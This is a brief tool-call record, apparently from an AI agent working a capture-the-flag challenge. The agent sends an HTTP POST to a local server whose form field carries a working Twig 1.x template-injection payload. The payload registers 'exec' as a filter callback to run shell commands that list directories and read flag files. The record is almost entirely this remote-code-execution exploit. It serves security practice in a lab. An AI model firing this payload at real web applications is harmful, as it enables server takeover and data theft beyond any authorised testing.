# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"Twig 1.x registerUndefinedFilterCallback RCE 执行命令读 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('ls / ; ls . ; cat /flag* /home/flag* 2\u003e/dev/null')}}"},"method":"POST","url":"http://127.0.0.1:8080/"},"identifier":"twig_rce_ls"}
```

